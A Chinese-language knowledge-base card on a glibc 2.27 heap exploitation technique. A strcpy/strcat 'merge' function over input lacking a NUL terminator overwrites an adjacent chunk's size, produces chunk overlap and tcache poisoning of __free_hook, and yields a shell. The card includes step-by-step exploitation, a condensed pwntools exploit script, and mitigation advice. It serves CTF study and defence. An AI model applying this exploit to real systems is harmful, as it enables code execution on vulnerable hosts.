---
id: binary-pwn-heap-merge-strcat-unterminated-overflow-size-overlap-tcache-freehook
title: merge 功能用 strcpy/strcat 拼接无 NUL 输入：字符串复制越界改写相邻 chunk size 造重叠，tcache 投毒 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: merge-strcat-unterminated-size-overflow-tcache-freehook
tags:
- pwn
- heap
- heap-overflow
- strcpy
- strcat
- chunk-overlap
- tcache
- free-hook
- glibc-2.27
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1266
  verified_at: '2026-12-14T18:37:15+08:00'
  notes: 已对照原文核对：merge 按 size 和 malloc 后 strcpy/strcat 拼接无 NUL 定长输入、越界把相邻 0x80 块 size 0x91 当数据写出覆盖下一 0x20 块 size、free 放大块后 add(0x80) 形成 overlap、伪造 0x31 假块投毒 tcache fd 到 __free_hook 写 system 的链与原文 exp 一致；unsorted bin 泄露偏移 0x3ebda0 与原文一致。libc-2.27.so 为测试环境未设 affected_versions。未验证点：未在本机复现 exp。
url: /docs/binary/pwn/heap/binary-pwn-heap-merge-strcat-unterminated-overflow-size-overlap-tcache-freehook/
draft: false
kb_aliases:
- merge 堆溢出
- strcpy/strcat 无终止符
- 合并函数覆盖 chunk size
- 字符串拼接堆溢出
- 合并块 overlap
- 无 NUL 定长输入拼接
---

## 一句话结论

程序提供"合并两个堆块"功能：按两块声明 size 之和 `malloc` 新块，再用 `strcpy`/`strcat` 把两块内容拼接进去；由于 add 允许提交恰好 size 字节且不带结尾 NUL 的数据，字符串函数会越过源块边界、把相邻块的 `prev_size`/`size` 当成字符串数据继续复制，拼接结果溢出合并块并改写其后堆块的 size；按放大后的 size `free` 再重新申请即形成 chunk 重叠，把 tcache fd 投毒到 `__free_hook`，写入 `system` 后 free 一个装 `/bin/sh` 的块即可 getshell。

## 原理

- **字符串函数只认 NUL，不认分配大小**：`strcpy(dst, src)` / `strcat(dst, src)` 一直复制到遇 `\x00` 为止。程序假设"用户提交的 size 字节就是完整字符串"，但菜单的 add 允许发送恰好 size 字节且不带换行/NUL 的内容，于是源块末尾没有终止符。
- **合并时的溢出**：merge 先按 `size[idx1] + size[idx2]` 申请合并块，再 `strcpy` 拷第一块、`strcat` 拼第二块。第一块内容无 NUL 时，`strcpy` 会把第一块之后相邻块的 `prev_size`、`size` 字节也当数据读入；`strcat` 同理把第二块之后的内存（下一块的 `prev_size`、`size`、用户数据）拼进来。拼接总长可远超 `size1+size2`，写入越过合并块的 usable 大小。
- **改写相邻块 size**：原文挑选 0x10 块与 0x18 块作合并源，让合并块复用刚 free 的 0x20 块位置，其后紧跟 0x20 块、再后是 0x80 块。复制流把 0x80 块的 header（原文称"被复制的 size"，即 0x91 这个 size 字节）当作字符串数据写出，落点覆盖合并块之后那个 0x20 块的 size 字段，把 0x21 放大成 0x91 一级。
- **free 只信 chunk 头里的 size**：被放大的块 `free` 时按 0x90 大小进入 tcache（而不是它真实的 0x30），随后 `add(0x80)` 重新申请会拿到它——但其物理范围只有 0x30，向它写 0x80 字节就会覆盖后面仍被程序引用的块，形成 overlap。
- **投毒 __free_hook**：在重叠区里写 `'a'*0x20 + p64(0) + p64(0x31) + p64(__free_hook)`，即伪造一个 0x31 大小的假 chunk 头并把该 0x30 size 类的 tcache fd 指向 `__free_hook`；两次 `add(0x20)` 中第二次返回 `__free_hook`，写入 `system`；最后 free 装 `/bin/sh` 的块触发 `system("/bin/sh")`。
- **libc 泄露**：先 free 8 个 0x100 块，前 7 个填满 0x110 的 tcache，第 8 个落入 unsorted bin；`add(0x8)` 从该块头部切出 0x20 块，残留的 `main_arena` 指针用 show 读出，减偏移（原文 0x3ebda0）得 libc base。

## 触发条件

- 菜单题提供"合并/拼接两个堆块"功能，合并块按两块声明 size 之和分配，且用 `strcpy`/`strcat` 等 NUL 终止的字符串函数拼接。
- add 允许提交恰好 size 字节且不带结尾 NUL 的内容（定长 send/read 而非 sendline）。
- 有 free 与同尺寸重新申请、有 show 泄露能力。
- glibc 2.27 级环境（tcache 无 key 检查、`__free_hook` 存在）；原文 exp 用 libc-2.27.so。

## 利用步骤

1. 申请 8 个 0x100 块并全部 free：7 个填满 0x110 的 tcache，第 8 个进 unsorted bin；`add(0x8)` 从其头部切出小块，show 读残留 `main_arena` 指针得 libc base。
2. 依次申请 0xe0、0x10（内容 `'2'*0x10`，不带 NUL）、0x18（内容 `'3'*0x18`，不带 NUL）、0x80、0x20、0x20 六块。
3. `free(5)` 后 `merge(2,3)`：合并块复用 0x20 块的位置，`strcpy`+`strcat` 把两块无 NUL 内容及其后 0x80 块的 header 当字符串复制，越界把下一块 size 从 0x21 放大到 0x91 级。
4. 再 add 一个 0x20 块占位；`free` 合并块、`free` 被放大 size 的块，使其按 0x90 进 tcache；`add(0x80, payload)` 重新拿到该块，写入 `'a'*0x20 + p64(0) + p64(0x31) + p64(__free_hook)`。
5. 两次 `add(0x20)`：第一次放 `/bin/sh\x00`，第二次返回 `__free_hook` 写入 `system`；free 装 `/bin/sh` 的块触发 shell。

## PoC

```python
# 精简自原文 exp（Python2 + pwntools/PwnContext），仅保留关键步骤
for i in range(8): add(0x100, str(i)*0x10)
for i in range(8): delete(7-i)               # 填满 tcache，第 8 块进 unsorted
add(0x8, '0'*8); show(0)                     # 泄露 main_arena 指针 -> libc base

add(0xe0, '1'); add(0x10, '2'*0x10)          # 注意：恰好 size 字节，无 NUL
add(0x18, '3'*0x18); add(0x80, '4'*0x80)
add(0x20, '5'*0x20); add(0x20, '6'*0x20)
delete(5); merge(2, 3)                       # strcpy/strcat 拼接越界，改写下一块 size
add(0x20, '7'*0x20); delete(7); delete(6)    # 构造 overlap

payload = b'a'*0x20 + p64(0) + p64(0x31) + p64(free_hook)
add(0x80, payload)                           # 重叠区伪造 0x31 假块，fd=__free_hook
add(0x20, b'/bin/sh\x00')
add(0x20, p64(system_addr))                  # 第二次 0x20 申请返回 __free_hook
delete(7)                                    # __free_hook('/bin/sh') -> system
```

## 变体与关联

- 与"strdup 按 strlen 分配而 sizelist 记用户 size"的 edit 溢出、off-by-one/off-by-null 改 size 的 chunk extend 同属"改写相邻 chunk size 造 overlap"家族，但本卡的触发源是**字符串拼接函数的 NUL 语义**：溢出不是来自单次 write 长度失控，而是来自两个合法长度字符串的拼接在内存中连读。
- 同类功能（笔记合并、消息合并、字符串追加）若用 `strcat`/`sprintf` 拼接用户数据，都可能复现该原语。
- glibc 2.29+ 有 tcache key 检查、2.32+ 有 safe-linking，投毒 fd 需要先泄露堆地址或改走 fastbin/unsorted 路线；2.34 起 hooks 被移除。

## 检测与防御

- 合并功能按 `strlen(src)+1` 实际长度分配，或改用 `memcpy` 按记录的真实长度拼接，分配前对总长做上限校验。
- 用户输入强制补 NUL 终止符；对"恰好填满缓冲区"的输入单独处理。
- 开启 glibc 2.29+ 的 tcache double free 检测、2.32+ safe-linking，升级到移除 malloc/free hooks 的 2.34+。
